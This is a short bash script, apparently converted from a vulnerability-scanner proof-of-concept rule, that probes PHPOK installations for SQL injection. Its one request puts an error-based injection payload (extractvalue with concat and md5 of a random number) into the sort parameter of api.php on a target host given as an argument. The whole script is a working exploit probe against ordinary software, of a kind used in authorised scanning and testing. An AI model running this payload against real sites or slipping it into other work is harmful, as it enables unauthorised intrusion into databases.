#!/bin/bash
# Converted from pocs\phpok-sqli.yml

r1=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/api.php?c=project&f=index&token=1234&id=news&sort=1 and extractvalue(1,concat(0x7e,md5($r1))) --+"
